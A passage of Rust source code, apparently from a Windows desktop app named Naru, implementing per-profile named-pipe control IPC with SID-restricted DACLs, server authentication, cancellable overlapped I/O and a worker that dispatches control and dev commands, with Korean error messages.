            ControlAction::QueueMove { .. } => Self::QueueMoved,
            ControlAction::RoutinePause => Self::RoutinePaused,
            ControlAction::RoutineResume => Self::RoutineResumed,
        }
    }

    fn from_pipe_reply(reply: PipeReply) -> Self {
        match reply {
            PipeReply::ExecStarted(data) => Self::ExecStarted { data },
            PipeReply::ExecCancelled => Self::ExecCancelled,
            PipeReply::ExecPolled(data) => Self::ExecPolled { data },
            PipeReply::ReplEvaluated(data) => Self::ReplEvaluated { data },
            PipeReply::ReplResetDone(data) => Self::ReplResetDone { data },
        }
    }

    fn confirm(self, action: &ControlAction) -> Result<(), String> {
        match (action, self) {
            (ControlAction::Stop, Self::Stopped)
            | (ControlAction::Archive, Self::Archived)
            | (ControlAction::Restore, Self::Restored)
            | (ControlAction::Delete, Self::Deleted)
            | (ControlAction::SendMessage { .. }, Self::MessageAccepted)
            | (ControlAction::QueueEdit { .. }, Self::QueueEdited)
            | (ControlAction::QueueRemove { .. }, Self::QueueRemoved)
            | (ControlAction::QueueSendNow { .. }, Self::QueueSentNow)
            | (ControlAction::QueueMove { .. }, Self::QueueMoved)
            | (ControlAction::RoutinePause, Self::RoutinePaused)
            | (ControlAction::RoutineResume, Self::RoutineResumed) => Ok(()),
            (_, Self::Rejected { error }) => Err(error),
            _ => Err(action.unknown().into()),
        }
    }

    fn confirm_dev(self, command: &PipeCommand) -> Result<PipeReply, PipeRequestError> {
        match (command, self) {
            (PipeCommand::ExecStart { .. }, Self::ExecStarted { data }) => {
                Ok(PipeReply::ExecStarted(data))
            }
            (PipeCommand::ExecCancel { .. }, Self::ExecCancelled) => Ok(PipeReply::ExecCancelled),
            (PipeCommand::ExecPoll { .. }, Self::ExecPolled { data }) => {
                Ok(PipeReply::ExecPolled(data))
            }
            (PipeCommand::ReplEval { .. }, Self::ReplEvaluated { data }) => {
                Ok(PipeReply::ReplEvaluated(data))
            }
            (PipeCommand::ReplReset { .. }, Self::ReplResetDone { data }) => {
                Ok(PipeReply::ReplResetDone(data))
            }
            (_, Self::Rejected { error }) => Err(PipeRequestError::Rejected(error)),
            _ => Err(PipeRequestError::Protocol(command.unknown().into())),
        }
    }

    fn reject(text: &str) -> Self {
        // Bound UTF-8 and JSON expansion, and keep controls off the console.
        let error: String = text
            .chars()
            .filter(|ch| !ch.is_control())
            .take(512)
            .collect();
        Self::Rejected { error }
    }
}

struct Endpoint {
    name: Vec<u16>,
    sid: String,
}

enum ConnectionError {
    Missing,
    Closed,
    Busy,
    Unverified,
    Cancelled,
}

impl ConnectionError {
    fn message(self, action: &ControlAction) -> &'static str {
        match self {
            Self::Missing | Self::Closed if *action == ControlAction::Stop => NOT_RUNNING,
            Self::Missing | Self::Closed => "이 프로필의 나루 제어 연결이 전송 전에 닫혔습니다.",
            Self::Busy => BUSY,
            Self::Unverified => UNVERIFIED,
            Self::Cancelled => CANCELLED_MESSAGE,
        }
    }

    fn dev_message(self, command: &PipeCommand) -> &'static str {
        match self {
            Self::Missing | Self::Closed
                if matches!(command, PipeCommand::ExecCancel { .. } | PipeCommand::ReplReset { .. }) =>
            {
                NOT_RUNNING
            }
            Self::Missing | Self::Closed => "이 프로필의 나루 제어 연결이 전송 전에 닫혔습니다.",
            Self::Busy => BUSY,
            Self::Unverified => UNVERIFIED,
            Self::Cancelled => CANCELLED_MESSAGE,
        }
    }
}

impl Endpoint {
    fn of(profile: &Path) -> Result<Self, String> {
        let sid = user_sid(unsafe { GetCurrentProcess() })
            .map_err(|_| "현재 Windows 사용자 SID를 확인할 수 없습니다.")?;
        let mut fingerprint = Sha256::new();
        fingerprint.update(sid.as_bytes());
        fingerprint.update([0]);
        profile_key(profile, &mut fingerprint)
            .map_err(|_| "프로필 폴더의 실제 위치를 확인할 수 없습니다.")?;
        // The original name and stop request/reply remain compatible with older clients.
        let name = format!(
            r"\\.\pipe\naru-profile-stop-v1-{:x}",
            fingerprint.finalize()
        );
        Ok(Self {
            sid,
            name: wide(&name),
        })
    }

    fn listen(&self) -> io::Result<OwnedHandle> {
        let sddl = format!(
            "O:{}D:P(A;;0x{CLIENT_ACCESS:08x};;;{})",
            self.sid, self.sid
        );
        self.create_pipe_instance(true, 1, Some(&sddl))
    }

    fn listen_pool(&self, count: usize) -> io::Result<Vec<OwnedHandle>> {
        let max_instances = count.max(1) as u32;
        if max_instances == 1 {
            return Ok(vec![self.listen()?]);
        }
        // Grant current-user `GA` only while claiming all `max_instances == count` server handles
        // (including `WRITE_DAC` on instance 0 and `PIPE_ACCESS_DUPLEX` on instances 1..count),
        // then immediately lock the kernel pipe DACL down to `CLIENT_ACCESS`.
        let bootstrap_sddl = format!("O:{}D:P(A;;GA;;;{})", self.sid, self.sid);
        let mut pipes = Vec::with_capacity(count);
        pipes.push(self.create_pipe_instance(true, max_instances, Some(&bootstrap_sddl))?);
        for _ in 1..count {
            pipes.push(self.create_pipe_instance(false, max_instances, None)?);
        }
        self.lock_down_pipe_dacl(raw(&pipes[0]))?;
        for pipe in &pipes {
            verify_pipe_dacl(raw(pipe), &self.sid)?;
        }
        Ok(pipes)
    }

    fn lock_down_pipe_dacl(&self, pipe: HANDLE) -> io::Result<()> {
        let sddl = wide(&format!(
            "O:{}D:P(A;;0x{CLIENT_ACCESS:08x};;;{})",
            self.sid, self.sid
        ));
        let mut descriptor = PSECURITY_DESCRIPTOR::default();
        unsafe {
            ConvertStringSecurityDescriptorToSecurityDescriptorW(
                PCWSTR(sddl.as_ptr()),
                SDDL_REVISION_1,
                &mut descriptor,
                None,
            )
            .map_err(win_error)?;
        }
        let _memory = LocalMemory(descriptor.0);
        let mut dacl_present = windows::core::BOOL(0);
        let mut dacl: *mut ACL = ptr::null_mut();
        let mut dacl_defaulted = windows::core::BOOL(0);
        unsafe {
            GetSecurityDescriptorDacl(
                descriptor,
                &mut dacl_present,
                &mut dacl,
                &mut dacl_defaulted,
            )
            .map_err(win_error)?;
        }
        if !dacl_present.as_bool() || dacl.is_null() {
            return Err(io::ErrorKind::PermissionDenied.into());
        }
        unsafe {
            SetSecurityInfo(
                pipe,
                SE_KERNEL_OBJECT,
                DACL_SECURITY_INFORMATION | PROTECTED_DACL_SECURITY_INFORMATION,
                None,
                None,
                Some(dacl),
                None,
            )
            .ok()
            .map_err(win_error)
        }
    }

    fn create_pipe_instance(
        &self,
        first_instance: bool,
        max_instances: u32,
        sddl_str: Option<&str>,
    ) -> io::Result<OwnedHandle> {
        let mut descriptor = PSECURITY_DESCRIPTOR::default();
        if let Some(sddl_str) = sddl_str {
            let sddl = wide(sddl_str);
            unsafe {
                ConvertStringSecurityDescriptorToSecurityDescriptorW(
                    PCWSTR(sddl.as_ptr()),
                    SDDL_REVISION_1,
                    &mut descriptor,
                    None,
                )
                .map_err(win_error)?;
            }
        }
        let _memory = LocalMemory(descriptor.0);
        let security = SECURITY_ATTRIBUTES {
            nLength: size_of::<SECURITY_ATTRIBUTES>() as u32,
            lpSecurityDescriptor: descriptor.0,
            ..SECURITY_ATTRIBUTES::default()
        };
        let mut open_mode = PIPE_ACCESS_DUPLEX | FILE_FLAG_OVERLAPPED;
        if first_instance {
            open_mode |= FILE_FLAG_FIRST_PIPE_INSTANCE;
            if max_instances > 1 {
                open_mode |= FILE_FLAGS_AND_ATTRIBUTES(WRITE_DAC.0);
            }
        }
        let sec_ptr = sddl_str.map(|_| &security as *const SECURITY_ATTRIBUTES);
        let handle = owned(unsafe {
            CreateNamedPipeW(
                PCWSTR(self.name.as_ptr()),
                open_mode,
                PIPE_TYPE_BYTE | PIPE_READMODE_BYTE | PIPE_WAIT | PIPE_REJECT_REMOTE_CLIENTS,
                max_instances,
                PIPE_READ_CHUNK as u32,
                PIPE_READ_CHUNK as u32,
                0,
                sec_ptr,
            )
        })?;
        verify_pipe_dacl(raw(&handle), &self.sid)?;
        Ok(handle)
    }

    fn connect(&self, deadline: Instant) -> Result<OwnedHandle, ConnectionError> {
        self.connect_cancellable(deadline, None)
    }

    fn connect_cancellable(
        &self,
        deadline: Instant,
        cancel: Option<&AtomicBool>,
    ) -> Result<OwnedHandle, ConnectionError> {
        let mut saw_listener = false;
        loop {
            if cancel.is_some_and(|c| c.load(Ordering::Acquire)) {
                return Err(ConnectionError::Cancelled);
            }
            let opened = unsafe {
                CreateFileW(
                    PCWSTR(self.name.as_ptr()),
                    CLIENT_ACCESS,
                    FILE_SHARE_MODE(0),
                    None,
                    OPEN_EXISTING,
                    FILE_FLAG_OVERLAPPED | SECURITY_SQOS_PRESENT | SECURITY_ANONYMOUS,
                    None,
                )
            };
            match opened {
                Ok(handle) => return owned(handle).map_err(|_| ConnectionError::Unverified),
                Err(error) if error.code() == ERROR_FILE_NOT_FOUND.to_hresult() => {
                    return Err(if saw_listener {
                        ConnectionError::Closed
                    } else {
                        ConnectionError::Missing
                    });
                }
                Err(error) if error.code() == ERROR_PIPE_BUSY.to_hresult() => saw_listener = true,
                Err(_) => return Err(ConnectionError::Unverified),
            }
            let remaining = deadline.saturating_duration_since(Instant::now());
            if remaining.is_zero() {
                return Err(ConnectionError::Busy);
            }
            let wait_slice = if cancel.is_some() {
                remaining.min(CANCEL_POLL_SLICE)
            } else {
                remaining
            };
            if !unsafe { WaitNamedPipeW(PCWSTR(self.name.as_ptr()), wait_ms(wait_slice)) }.as_bool()
            {
                let error = windows::core::Error::from_thread().code();
                if error == ERROR_SEM_TIMEOUT.to_hresult() {
                    if Instant::now() >= deadline {
                        return Err(ConnectionError::Busy);
                    }
                    continue;
                } else if error == ERROR_FILE_NOT_FOUND.to_hresult() {
                    return Err(ConnectionError::Closed);
                } else {
                    return Err(ConnectionError::Unverified);
                }
            }
        }
    }

    fn wait_for_startup(&self, action: &ControlAction) -> Result<OwnedHandle, String> {
        let deadline = Instant::now() + STARTUP_WAIT;
        loop {
            let remaining = deadline.saturating_duration_since(Instant::now());
            if remaining.is_zero() {
                return Err("시작한 나루의 대화 제어 연결을 기다리는 시간이 지났습니다.".into());
            }
            match self.connect(deadline) {
                Ok(pipe) => return Ok(pipe),
                // Windows returns immediately when the pipe doesn't exist yet.
                Err(ConnectionError::Missing) => thread::sleep(remaining.min(STARTUP_RETRY)),
                Err(error) => return Err(error.message(action).into()),
            }
        }
    }

    fn wait_for_dev_startup_until(
        &self,
        deadline: Instant,
        cancel: Option<&AtomicBool>,
    ) -> Result<OwnedHandle, PipeRequestError> {
        loop {
            if cancel.is_some_and(|c| c.load(Ordering::Acquire)) {
                return Err(PipeRequestError::Cancelled);
            }
            let remaining = deadline.saturating_duration_since(Instant::now());
            if remaining.is_zero() {
                return Err(PipeRequestError::Timeout);
            }
            let step_deadline = deadline.min(Instant::now() + CONNECTION_WAIT);
            match self.connect_cancellable(step_deadline, cancel) {
                Ok(pipe) => return Ok(pipe),
                Err(ConnectionError::Cancelled) => return Err(PipeRequestError::Cancelled),
                Err(ConnectionError::Missing) | Err(ConnectionError::Busy) => {
                    let sleep_for = remaining.min(STARTUP_RETRY);
                    if sleep_for.is_zero() {
                        return Err(PipeRequestError::Timeout);
                    }
                    thread::sleep(sleep_for);
                }
                Err(ConnectionError::Closed) => {
                    return Err(PipeRequestError::Disconnected(
                        "이 프로필의 나루 제어 연결이 전송 전에 닫혔습니다.".into(),
                    ));
                }
                Err(ConnectionError::Unverified) => {
                    return Err(PipeRequestError::Disconnected(UNVERIFIED.into()));
                }
            }
        }
    }
}

fn profile_key(profile: &Path, digest: &mut Sha256) -> io::Result<()> {
    let directory = OpenOptions::new()
        .access_mode(FILE_READ_ATTRIBUTES.0)
        .custom_flags(FILE_FLAG_BACKUP_SEMANTICS.0)
        .open(profile)?;
    if !directory.metadata()?.is_dir() {
        return Err(io::ErrorKind::InvalidInput.into());
    }
    let handle = HANDLE(directory.as_raw_handle());
    let mut path = vec![0u16; 32_768];
    // FILE_NAME_NORMALIZED is the default modifier (zero).
    let length = unsafe { GetFinalPathNameByHandleW(handle, &mut path, VOLUME_NAME_NT) } as usize;
    if length == 0 || length >= path.len() {
        return Err(io::ErrorKind::InvalidData.into());
    }
    let path = String::from_utf16(&path[..length]).map_err(|_| io::ErrorKind::InvalidData)?;
    digest.update(path.trim_end_matches('\\').to_lowercase().as_bytes());

    // A case-sensitive Windows folder can hold two different profiles that
    // have the same case-folded path. The open directory distinguishes them.
    let mut identity = BY_HANDLE_FILE_INFORMATION::default();
    unsafe { GetFileInformationByHandle(handle, &mut identity) }.map_err(win_error)?;
    digest.update(identity.dwVolumeSerialNumber.to_le_bytes());
    digest.update(identity.nFileIndexHigh.to_le_bytes());
    digest.update(identity.nFileIndexLow.to_le_bytes());
    Ok(())
}

#[repr(C)]
struct RawAceHeader {
    ace_type: u8,
    ace_flags: u8,
    ace_size: u16,
}

#[repr(C)]
struct RawAccessAllowedAce {
    header: RawAceHeader,
    mask: u32,
    sid_start: u32,
}

const ACCESS_ALLOWED_ACE_TYPE_RAW: u8 = 0;
const INHERITED_ACE_FLAG_RAW: u8 = 0x10;

pub fn audit_pipe_dacl(pipe: &OwnedHandle) -> io::Result<PipeDaclAudit> {
    inspect_pipe_dacl(raw(pipe))
}

fn inspect_pipe_dacl(pipe: HANDLE) -> io::Result<PipeDaclAudit> {
    let mut owner = PSID::default();
    let mut dacl: *mut ACL = ptr::null_mut();
    let mut descriptor = PSECURITY_DESCRIPTOR::default();
    let result = unsafe {
        GetSecurityInfo(
            pipe,
            SE_KERNEL_OBJECT,
            OWNER_SECURITY_INFORMATION | DACL_SECURITY_INFORMATION,
            Some(&mut owner),
            None,
            Some(&mut dacl),
            None,
            Some(&mut descriptor),
        )
    };
    let _memory = LocalMemory(descriptor.0);
    result.ok().map_err(win_error)?;
    let owner_sid = sid_text(owner)?;

    let mut control = 0u16;
    let mut revision = 0u32;
    unsafe { GetSecurityDescriptorControl(descriptor, &mut control, &mut revision) }
        .map_err(win_error)?;
    let dacl_protected = (control & SE_DACL_PROTECTED.0) != 0;

    if dacl.is_null() {
        return Ok(PipeDaclAudit {
            owner_sid,
            dacl_protected,
            allowed_sids: Vec::new(),
            unexpected_aces: 1,
        });
    }

    let ace_count = unsafe { (*dacl).AceCount } as u32;
    let mut allowed_sids = Vec::new();
    let mut unexpected_aces = 0usize;
    for idx in 0..ace_count {
        let mut ace_ptr: *mut c_void = ptr::null_mut();
        unsafe { GetAce(dacl, idx, &mut ace_ptr) }.map_err(win_error)?;
        if ace_ptr.is_null() {
            unexpected_aces += 1;
            continue;
        }
        let header = unsafe { &*(ace_ptr as *const RawAceHeader) };
        if header.ace_type != ACCESS_ALLOWED_ACE_TYPE_RAW
            || (header.ace_flags & INHERITED_ACE_FLAG_RAW) != 0
            || (header.ace_size as usize) < size_of::<RawAccessAllowedAce>()
        {
            unexpected_aces += 1;
            continue;
        }
        let allowed = ace_ptr as *const RawAccessAllowedAce;
        let sid_ptr = PSID(unsafe { ptr::addr_of!((*allowed).sid_start) } as *mut c_void);
        match sid_text(sid_ptr) {
            Ok(sid) => allowed_sids.push(sid),
            Err(_) => unexpected_aces += 1,
        }
    }

    Ok(PipeDaclAudit {
        owner_sid,
        dacl_protected,
        allowed_sids,
        unexpected_aces,
    })
}

fn verify_pipe_dacl(pipe: HANDLE, expected_sid: &str) -> io::Result<()> {
    let audit = inspect_pipe_dacl(pipe)?;
    if audit.owner_sid != expected_sid
        || !audit.dacl_protected
        || audit.unexpected_aces != 0
        || audit.allowed_sids.is_empty()
        || audit.allowed_sids.iter().any(|sid| sid != expected_sid)
    {
        return Err(io::ErrorKind::PermissionDenied.into());
    }
    Ok(())
}

fn authenticate_server(pipe: HANDLE, sid: &str) -> io::Result<OwnedHandle> {
    verify_pipe_dacl(pipe, sid)?;
    let mut pid = 0;
    unsafe { GetNamedPipeServerProcessId(pipe, &mut pid) }.map_err(win_error)?;
    let process = owned(
        unsafe {
            OpenProcess(
                PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_SYNCHRONIZE,
                false,
                pid,
            )
        }
        .map_err(win_error)?,
    )?;
    if user_sid(raw(&process))? != sid {
        return Err(io::ErrorKind::PermissionDenied.into());
    }
    let mut verified_pid = 0;
    unsafe { GetNamedPipeServerProcessId(pipe, &mut verified_pid) }.map_err(win_error)?;
    if verified_pid != pid || unsafe { WaitForSingleObject(raw(&process), 0) } != WAIT_TIMEOUT {
        return Err(io::ErrorKind::PermissionDenied.into());
    }
    Ok(process)
}

fn user_sid(process: HANDLE) -> io::Result<String> {
    let mut token = HANDLE::default();
    unsafe { OpenProcessToken(process, TOKEN_QUERY, &mut token) }.map_err(win_error)?;
    let token = owned(token)?;
    let mut size = 0;
    let _ = unsafe { GetTokenInformation(raw(&token), TokenUser, None, 0, &mut size) };
    if !(size_of::<TOKEN_USER>() as u32..=65_536).contains(&size) {
        return Err(io::ErrorKind::InvalidData.into());
    }
    let mut storage = vec![0usize; (size as usize).div_ceil(size_of::<usize>())];
    // The buffer provides aligned storage for TOKEN_USER and its SID.
    unsafe {
        GetTokenInformation(
            raw(&token),
            TokenUser,
            Some(storage.as_mut_ptr().cast()),
            size,
            &mut size,
        )
        .map_err(win_error)?;
        sid_text((*storage.as_ptr().cast::<TOKEN_USER>()).User.Sid)
    }
}

fn sid_text(sid: PSID) -> io::Result<String> {
    let mut text = PWSTR::null();
    unsafe { ConvertSidToStringSidW(sid, &mut text) }.map_err(win_error)?;
    let _memory = LocalMemory(text.0.cast());
    unsafe { text.to_string() }.map_err(|_| io::ErrorKind::InvalidData.into())
}

struct LocalMemory(*mut c_void);

impl Drop for LocalMemory {
    fn drop(&mut self) {
        if !self.0.is_null() {
            unsafe {
                let _ = LocalFree(Some(HLOCAL(self.0)));
            }
        }
    }
}

fn owned(handle: HANDLE) -> io::Result<OwnedHandle> {
    if handle.is_invalid() {
        return Err(io::Error::last_os_error());
    }
    Ok(unsafe { OwnedHandle::from_raw_handle(handle.0) })
}

fn raw(handle: &OwnedHandle) -> HANDLE {
    HANDLE(handle.as_raw_handle())
}

fn event() -> io::Result<OwnedHandle> {
    owned(unsafe { CreateEventW(None, true, false, PCWSTR::null()) }.map_err(win_error)?)
}

fn wide(text: &str) -> Vec<u16> {
    text.encode_utf16().chain(Some(0)).collect()
}

fn win_error(error: windows::core::Error) -> io::Error {
    let code = error.code().0 as u32;
    if code & 0xffff_0000 == 0x8007_0000 {
        io::Error::from_raw_os_error((code & 0xffff) as i32)
    } else {
        io::Error::other(error)
    }
}

fn wait_ms(duration: Duration) -> u32 {
    duration.as_millis().clamp(1, u128::from(INFINITE - 1)) as u32
}

fn wait(event: HANDLE, shutdown: Option<HANDLE>, deadline: Option<Instant>) -> io::Result<()> {
    wait_cancellable(event, shutdown, deadline, None)
}

fn wait_cancellable(
    event: HANDLE,
    shutdown: Option<HANDLE>,
    deadline: Option<Instant>,
    cancel: Option<&AtomicBool>,
) -> io::Result<()> {
    loop {
        if cancel.is_some_and(|c| c.load(Ordering::Acquire)) {
            return Err(io::ErrorKind::Interrupted.into());
        }
        let timeout = match (deadline, cancel) {
            (Some(deadline), Some(_)) => {
                let remaining = deadline.saturating_duration_since(Instant::now());
                if remaining.is_zero() {
                    0
                } else {
                    wait_ms(remaining.min(CANCEL_POLL_SLICE))
                }
            }
            (Some(deadline), None) => {
                let remaining = deadline.saturating_duration_since(Instant::now());
                if remaining.is_zero() {
                    0
                } else {
                    wait_ms(remaining)
                }
            }
            (None, Some(_)) => wait_ms(CANCEL_POLL_SLICE),
            (None, None) => INFINITE,
        };
        let outcome = match shutdown {
            Some(shutdown) => unsafe { WaitForMultipleObjects(&[shutdown, event], false, timeout) },
            None => unsafe { WaitForSingleObject(event, timeout) },
        };
        if outcome == WAIT_TIMEOUT {
            if cancel.is_some_and(|c| c.load(Ordering::Acquire)) {
                return Err(io::ErrorKind::Interrupted.into());
            }
            if deadline.is_none_or(|d| Instant::now() < d) && cancel.is_some() {
                continue;
            }
            return Err(io::ErrorKind::TimedOut.into());
        } else if shutdown.is_some() && outcome == WAIT_OBJECT_0 {
            return Err(io::ErrorKind::Interrupted.into());
        } else if outcome.0 == WAIT_OBJECT_0.0 + u32::from(shutdown.is_some()) {
            return Ok(());
        } else {
            return Err(io::Error::last_os_error());
        }
    }
}

fn operation(
    pipe: HANDLE,
    shutdown: Option<HANDLE>,
    deadline: Option<Instant>,
    start: impl FnOnce(&mut OVERLAPPED) -> windows::core::Result<()>,
) -> io::Result<usize> {
    operation_cancellable(pipe, shutdown, deadline, None, start)
}

fn operation_cancellable(
    pipe: HANDLE,
    shutdown: Option<HANDLE>,
    deadline: Option<Instant>,
    cancel: Option<&AtomicBool>,
    start: impl FnOnce(&mut OVERLAPPED) -> windows::core::Result<()>,
) -> io::Result<usize> {
    if is_stopping(shutdown) || cancel.is_some_and(|c| c.load(Ordering::Acquire)) {
        return Err(io::ErrorKind::Interrupted.into());
    }
    if deadline.is_some_and(|deadline| deadline <= Instant::now()) {
        return Err(io::ErrorKind::TimedOut.into());
    }
    let event = event()?;
    let mut overlapped = OVERLAPPED {
        hEvent: raw(&event),
        ..OVERLAPPED::default()
    };
    let mut transferred = 0;
    match start(&mut overlapped) {
        Ok(()) => {}
        Err(error) if error.code() == ERROR_PIPE_CONNECTED.to_hresult() => return Ok(0),
        Err(error) if error.code() == ERROR_IO_PENDING.to_hresult() => {
            if let Err(error) = wait_cancellable(raw(&event), shutdown, deadline, cancel) {
                unsafe {
                    // Cancellation can race completion. Collect the operation
                    // before any stack buffer or OVERLAPPED can be released.
                    let _ = CancelIoEx(pipe, Some(&overlapped));
                    let _ = GetOverlappedResult(pipe, &overlapped, &mut transferred, true);
                }
                return Err(error);
            }
        }
        Err(error) => return Err(win_error(error)),
    }
    unsafe { GetOverlappedResult(pipe, &overlapped, &mut transferred, false) }
        .map_err(win_error)?;
    Ok(transferred as usize)
}

fn is_stopping(shutdown: Option<HANDLE>) -> bool {
    shutdown.is_some_and(|event| unsafe { WaitForSingleObject(event, 0) } == WAIT_OBJECT_0)
}

fn read(
    pipe: HANDLE,
    shutdown: Option<HANDLE>,
    deadline: Instant,
    bytes: &mut [u8],
) -> io::Result<usize> {
    read_cancellable(pipe, shutdown, deadline, None, bytes)
}

fn read_cancellable(
    pipe: HANDLE,
    shutdown: Option<HANDLE>,
    deadline: Instant,
    cancel: Option<&AtomicBool>,
    bytes: &mut [u8],
) -> io::Result<usize> {
    operation_cancellable(pipe, shutdown, Some(deadline), cancel, |op| unsafe {
        ReadFile(pipe, Some(bytes), None, Some(op))
    })
}

fn read_line(
    pipe: HANDLE,
    shutdown: Option<HANDLE>,
    deadline: Instant,
    max: usize,
) -> io::Result<Vec<u8>> {
    read_line_cancellable(pipe, shutdown, deadline, None, max)
}

fn read_line_cancellable(
    pipe: HANDLE,
    shutdown: Option<HANDLE>,
    deadline: Instant,
    cancel: Option<&AtomicBool>,
    max: usize,
) -> io::Result<Vec<u8>> {
    let mut bytes = Vec::new();
    let mut chunk = [0; PIPE_READ_CHUNK];
    while bytes.len() < max {
        let remaining = (max - bytes.len()).min(chunk.len());
        let size = read_cancellable(pipe, shutdown, deadline, cancel, &mut chunk[..remaining])?;
        if size == 0 {
            return Err(io::ErrorKind::UnexpectedEof.into());
        }
        if let Some(offset) = chunk[..size].iter().position(|&byte| byte == b'\n') {
            if offset + 1 != size {
                return Err(io::ErrorKind::InvalidData.into());
            }
            bytes.extend_from_slice(&chunk[..offset]);
            return Ok(bytes);
        }
        bytes.extend_from_slice(&chunk[..size]);
    }
    Err(io::ErrorKind::InvalidData.into())
}

fn write_all(
    pipe: HANDLE,
    shutdown: Option<HANDLE>,
    deadline: Instant,
    bytes: &[u8],
) -> io::Result<()> {
    write_all_cancellable(pipe, shutdown, deadline, None, bytes)
}

fn write_all_cancellable(
    pipe: HANDLE,
    shutdown: Option<HANDLE>,
    deadline: Instant,
    cancel: Option<&AtomicBool>,
    mut bytes: &[u8],
) -> io::Result<()> {
    while !bytes.is_empty() {
        let size = operation_cancellable(pipe, shutdown, Some(deadline), cancel, |op| unsafe {
            WriteFile(pipe, Some(bytes), None, Some(op))
        })?;
        if size == 0 {
            return Err(io::ErrorKind::WriteZero.into());
        }
        bytes = &bytes[size..];
    }
    Ok(())
}

struct DevJob {
    request: WireRequest,
    id: String,
    result: Arc<Mutex<Option<Reply>>>,
    done: Arc<OwnedHandle>,
}

struct DevWorkerExecutor<H, D> {
    shared: Arc<DevSharedHandlers<H, D>>,
    tx: Option<mpsc::SyncSender<DevJob>>,
}

impl<H, D> DevWorkerExecutor<H, D>
where
    H: Fn(ControlAction, &str) -> Result<(), String> + Send + Sync + 'static,
    D: Fn(PipeCommand, &str) -> Result<PipeReply, String> + Send + Sync + 'static,
{
    fn new(shared: Arc<DevSharedHandlers<H, D>>) -> Self {
        let mut this = Self { shared, tx: None };
        this.ensure_runner();
        this
    }

    fn ensure_runner(&mut self) {
        if self.tx.is_some() {
            return;
        }
        let (tx, rx) = mpsc::sync_channel::<DevJob>(1);
        let shared = Arc::clone(&self.shared);
        if thread::Builder::new()
            .name("naru-profile-control-exec".into())
            .spawn(move || {
                while let Ok(job) = rx.recv() {
                    let reply = match job.request {
                        WireRequest::Legacy(action) => {
                            let success = Reply::success(&action);
                            match catch_unwind(AssertUnwindSafe(|| {
                                (shared.legacy)(action, &job.id)
                            })) {
                                Ok(Ok(())) => success,
                                Ok(Err(error)) => Reply::reject(&error),
                                Err(_) => Reply::Unknown,
                            }
                        }
                        WireRequest::Dev(command) => {
                            let is_repl_eval = matches!(command, PipeCommand::ReplEval { .. });
                            if is_repl_eval {
                                // Reserve at least one pipe worker lane (`DEV_PIPE_WORKERS - 1` cap)
                                // so `ExecCancel`, `ReplReset`, `ExecPoll`, and `Stop` never starve.
                                let prev =
                                    shared.active_repl_evals.fetch_add(1, Ordering::AcqRel);
                                if prev >= DEV_PIPE_WORKERS.saturating_sub(1) {
                                    shared.active_repl_evals.fetch_sub(1, Ordering::AcqRel);
                                    *lock_slot(&job.result) = Some(Reply::reject(BUSY));
                                    unsafe {
                                        let _ = SetEvent(raw(&job.done));
                                    }
                                    continue;
                                }
                            }
                            struct ReplEvalGuard<'a>(&'a AtomicUsize, bool);
                            impl Drop for ReplEvalGuard<'_> {
                                fn drop(&mut self) {
                                    if self.1 {
                                        self.0.fetch_sub(1, Ordering::AcqRel);
                                    }
                                }
                            }
                            let _repl_guard =
                                ReplEvalGuard(&shared.active_repl_evals, is_repl_eval);
                            match catch_unwind(AssertUnwindSafe(|| (shared.dev)(command, &job.id)))
                            {
                                Ok(Ok(reply)) => Reply::from_pipe_reply(reply),
                                Ok(Err(error)) => Reply::reject(&error),
                                Err(_) => Reply::Unknown,
                            }
                        }
                    };
                    *lock_slot(&job.result) = Some(reply);
                    unsafe {
                        let _ = SetEvent(raw(&job.done));
                    }
                }
            })
            .is_ok()
        {
            self.tx = Some(tx);
        }
    }

    fn run(&mut self, request: WireRequest, id: &str, shutdown: Option<HANDLE>) -> Reply {
        if is_stopping(shutdown) {
            return Reply::reject("나루의 대화 제어 수신기가 종료 중입니다.");
        }
        let budget = match &request {
            WireRequest::Legacy(action) => action.preparation_budget(),
            WireRequest::Dev(cmd) => cmd.handler_budget(),
        };
        let Ok(done_ev) = event() else {
            return Reply::reject(BUSY);
        };
        let done = Arc::new(done_ev);
        let result = Arc::new(Mutex::new(None));
        self.ensure_runner();
        let Some(tx) = self.tx.as_ref() else {
            return Reply::reject("대화 제어 요청을 처리하는 작업을 시작할 수 없습니다.");
        };
        let job = DevJob {
            request,
            id: id.to_owned(),
            result: Arc::clone(&result),
            done: Arc::clone(&done),
        };
        if tx.send(job).is_err() {
            self.tx = None;
            return Reply::Unknown;
        }
        let handler_deadline = Instant::now() + HANDLER_WAIT + budget;
        if wait(raw(&done), shutdown, Some(handler_deadline)).is_err() {
            // The runner is still blocked past its deadline; detach it so this pipe instance
            // remains responsive for future peers.
            self.tx = None;
            return Reply::Unknown;
        }
        let reply = lock_slot(&result).take();
        reply.unwrap_or(Reply::Unknown)
    }
}

fn listen_dev_worker<H, D>(
    pipe: OwnedHandle,
    shutdown: Arc<OwnedHandle>,
    shared: Arc<DevSharedHandlers<H, D>>,
) where
    H: Fn(ControlAction, &str) -> Result<(), String> + Send + Sync + 'static,
    D: Fn(PipeCommand, &str) -> Result<PipeReply, String> + Send + Sync + 'static,
{
    let mut executor = DevWorkerExecutor::new(shared);
    let pipe_raw = raw(&pipe);
    let shutdown_raw = Some(raw(&shutdown));
    loop {
        match operation(pipe_raw, shutdown_raw, None, |op| unsafe {
            ConnectNamedPipe(pipe_raw, Some(op))
        }) {
            Ok(_) => {
                let reply = match read_line(
                    pipe_raw,
                    shutdown_raw,
                    Instant::now() + REQUEST_WAIT,
                    DEV_REQUEST_LIMIT,
                ) {
                    Ok(frame) => match parse_wire_request(&frame) {
                        Some((req, id)) => Some(executor.run(req, id, shutdown_raw)),
                        None => Some(Reply::reject(BAD_REQUEST)),
                    },
                    Err(error) if error.kind() == io::ErrorKind::InvalidData => {
                        Some(Reply::reject(BAD_REQUEST))
                    }
                    Err(_) => None,
                };
                if let Some(reply) = reply {
                    send_reply_frame(pipe_raw, shutdown_raw, &reply);
                }
            }
            Err(error) if error.raw_os_error() == Some(ERROR_NO_DATA.0 as i32) => {}
            Err(_) => return,
        }
        if let Err(error) = unsafe { DisconnectNamedPipe(pipe_raw) } {
            if error.code() != ERROR_PIPE_NOT_CONNECTED.to_hresult() {
                return;
            }
        }
    }
}

fn send_reply_frame(pipe: HANDLE, shutdown: Option<HANDLE>, reply: &Reply) {
    if let Ok(mut body) = serde_json::to_vec(reply) {
        body.push(b'\n');
        if body.len() > DEV_REPLY_LIMIT {
            body = r#"{"status":"rejected","error":"프로필 제어 응답이 크기 상한을 초과했습니다."}"#
                .as_bytes()
                .to_vec();
